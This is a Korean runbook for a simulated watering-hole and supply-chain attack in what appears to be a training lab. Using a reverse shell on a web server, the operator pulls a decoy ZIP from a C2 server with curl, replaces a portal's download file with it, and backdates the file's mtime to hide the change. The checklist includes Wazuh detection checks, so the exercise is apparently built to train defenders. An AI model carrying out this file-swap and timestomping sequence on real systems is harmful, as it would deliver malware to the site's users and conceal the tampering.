# 4단계 — 워터링홀 · 공급망 공격 모사

> 1단계 웹 EC2 셸 필요. 포털 다운로드 파일 교체.

## 사전 준비 (Kali)

```bash
# 워터링홀 모사 ZIP 빌드 (실행 표식만, 리버스셸 없음 — S-06)
bash stage4-wateringhole-supply/01-build-watering-zip.sh
# → build/skylogis_waybill_form.zip 생성

# ZIP을 C2 HTTP 서버 디렉토리에 복사
cp stage4-wateringhole-supply/build/skylogis_waybill_form.zip ~/c2-http/watering-payload.zip
```

---

## STEP 1 — 포털 다운로드 파일 교체 (웹 EC2 셸)

> 1단계에서 유지 중인 웹 EC2 리버스셸에서 수행.

```bash
# A4-01: 원본 확인 + 해시 기록
DOWNLOADS="/var/www/skylogis/downloads"
TARGET="skylogis_waybill_form.zip"

ls -la "$DOWNLOADS/$TARGET"
sha256sum "$DOWNLOADS/$TARGET"
```

```bash
# A4-02: 모사 ZIP 다운로드 + 교체
curl -s http://10.30.10.20:8888/watering-payload.zip -o /tmp/watering-payload.zip

cp "$DOWNLOADS/$TARGET" "$DOWNLOADS/${TARGET}.bak"
cp /tmp/watering-payload.zip "$DOWNLOADS/$TARGET"

sha256sum "$DOWNLOADS/$TARGET"
```

```bash
# A4-03: mtime 조작 (ctime은 바뀜 → 분석 포인트)
touch -r "$DOWNLOADS/${TARGET}.bak" "$DOWNLOADS/$TARGET"
stat "$DOWNLOADS/$TARGET"
```

---

## STEP 2 — 거래처 역할 다운로드 (거래처 단말)

> 구건호가 핫스팟 IP로 2~3회 접속하여 다운로드. 팀원이 수동 수행.

1. 브라우저에서 `https://skylogis.co/downloads/` 접속
2. 운송장 양식 다운로드
3. WinRAR로 열기 → 미끼 더블클릭
4. `%TEMP%\skylogis_stage4_marker.txt` 생성 확인

---

## 완료 체크리스트

- [ ] 포털 원본 파일 해시 기록
- [ ] 모사 ZIP으로 교체 완료
- [ ] mtime 조작 (ctime 불일치 → 포렌식 포인트)
- [ ] 거래처 역할 다운로드 + 표식 파일 생성 확인
- [ ] Wazuh FIM `syscheck` 경보 발생 확인
- [ ] 시각 기록 (각 행위 ID별 UTC 타임스탬프)
